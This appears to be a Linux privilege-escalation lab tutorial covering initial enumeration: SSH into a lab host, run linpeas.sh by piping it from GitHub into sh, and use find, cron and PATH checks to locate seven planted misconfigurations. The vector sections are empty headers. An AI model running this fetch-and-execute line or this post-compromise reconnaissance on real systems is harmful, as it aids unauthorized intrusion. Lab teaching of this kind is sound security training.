# Phase 0 foothold and enumeration
A threat actor starts with what every attacker has after credential theft or phishing: an unprivileged shell. The first move is enumeration - mapping what is misconfigured, unusual, or writable. That is your Phase 0: find the seven deployed vectors before exploiting any of them.
## Connect and Confirm
SSH to `192.168..3.205` as `bthomas` on port `10001`:
```
ssh -p 10001 bthomas@192.168.3.205
id; sudo -l
```

## Automated Discovery: linpeas.sh
```
# from the victim shell
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
# (offline lab alternative: scp linpeas.sh in, then: bash linpeas.sh)
```
* `curl` - downloads content of a URL
* `-s` - silent: hides progress and errors 
* `-L` - follows redirection
* Pipes into `sh` which is the shell program

linpeas colours findings by likelihood - red/yellow items map directly to this lab:

linpeas section | Lab vector it reveals
-- | --
SUID binaries | V7 (/opt/lab/bin/python3 stands out from stock /usr/bin/*)
sudo (sudo -l output) | V2 (NOPASSWD: /usr/bin/find /opt/lab/tools/*)
Cron jobs & writable cron files | V1, V3, V4 (/etc/cron.d/lab-*, world-writable scripts, the missing agent binary)
Writable PATH dirs / PATH abuse | V5 (/etc/profile.d/lab-path.sh → /opt/lab/bin)
World-writable directories | V1, V4, V5, V6 (/opt/lab/bin 0777; V6's /etc/update-motd.d 777)
Credentials in files | (covered by general hunt; grep -r password /opt /var/www habit)

## Manual Enumeration
```
id; sudo -l                                     # who am I, what can I run as root?
find / -perm -4000 -type f 2>/dev/null          # SUID binaries          → V7
ls -la /etc/cron.d/ /etc/crontab                # root-scheduled jobs    → V1, V3, V4
grep -R "" /etc/cron.d/ 2>/dev/null             # which scripts root runs
find /opt /usr/local /etc -writable -type d 2>/dev/null   # writable dirs → V1, V4, V5, V6
find /opt /etc -writable -type f 2>/dev/null    # writable root-owned files → V3
cat /etc/profile.d/*.sh                         # PATH manipulation      → V5
```
| Commands | Output |
| - | - |
`find / -perm -4000 -type f` | search everything (/ = start at the top of the filesystem) for regular files (-type f) whose permission bits include octal 4000. Expected output: stock files like /usr/bin/sudo, /usr/bin/su, /usr/bin/mount - and, on this lab, the anomaly /opt/lab/bin/python3.
`2>/dev/null` | 2>... redirects errors; /dev/null is the "throw it away" device. Without this, find floods the screen with Permission denied for system folders you cannot read.
`ls -la /etc/cron.d/ /etc/crontab` | Long list (`ls -l`) of the scheduler's job files, including hidden files (`-a`)
`grep -R ""` /etc/cron.d/ | `grep` searches for text; `-R` = recursive (walk into subfolders); the empty pattern "" matches every line. 
`find /opt /usr/local /etc -writable -type d` | the same find, but limited to those three roots, listing directories (`-type d`) that you may write to (`-writable`).
`find /opt /etc -writable -type f` | Regular files you can write to. A root-owned file that you can rewrite is V3.
`cat /etc/profile.d/*.sh` | cat prints file contents; `*.sh` is a glob: the shell expands it to every name ending in `.sh`. These files run at login and can set PATH - V5 hides here.

# V1 - Writable Directory + Root Cron (Script Hijack)

# V2 - sudo NOPASSWD Wildcard Command (find)

# V3 - World-Writable Root Cron Script

# V4 - Missing Binary on a Writable Path

# V5 - Root PATH Hijack (profile.d)

# V6 - World-Writable MOTD Directory

# 